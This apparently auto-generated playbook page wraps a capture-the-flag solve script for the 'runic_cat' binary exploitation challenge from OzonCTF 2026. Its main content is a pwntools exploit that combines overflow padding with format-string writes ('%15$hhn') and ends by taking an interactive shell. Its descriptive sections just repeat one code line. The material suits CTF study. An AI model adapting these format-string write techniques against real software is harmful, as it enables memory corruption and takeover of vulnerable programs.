# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-83EB5056C0B41582`
> Repository: bysmaks/OzonCTF-2026
> Original path: pwn/runic_cat/solve/solve.py
> Source: https://github.com/bysmaks/OzonCTF-2026/blob/22aac9853fdfd7b15458e4305df45b106a5b70d4/pwn/runic_cat/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** OzonCTF 2026
**Difficulty:** 

## Description

context.log_level = "debug" p = remote("0.0.0.0", 13337)

## Concept

context.log_level = "debug" p = remote("0.0.0.0", 13337)

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

context.log_level = "debug" p = remote("0.0.0.0", 13337)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
from pwn import *

#context.log_level = "debug"
p = process("../deploy/chall")
#p = remote("0.0.0.0", 13337)

p.sendline(b"2")
p.sendline(b"n" * 32 + b"p")

p.sendline(b"2")
p.sendline(b"n" * 40 + b"6")

p.sendline(b"2")
p.sendline(b"%32x%15$hhn")
p.sendline(b"1")

p.sendline(b"2")
p.sendline(b"n" * 40 + b"7")

p.sendline(b"2")
p.sendline(b"%42x%15$hhn")
p.sendline(b"1")

p.sendline(b"2")
p.sendline(b"n" * 40 + b"3")

p.sendline(b"4")

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `bysmaks/OzonCTF-2026`
- Path: `pwn/runic_cat/solve/solve.py`
- Commit: `22aac9853fdfd7b15458e4305df45b106a5b70d4`
- URL: https://github.com/bysmaks/OzonCTF-2026/blob/22aac9853fdfd7b15458e4305df45b106a5b70d4/pwn/runic_cat/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
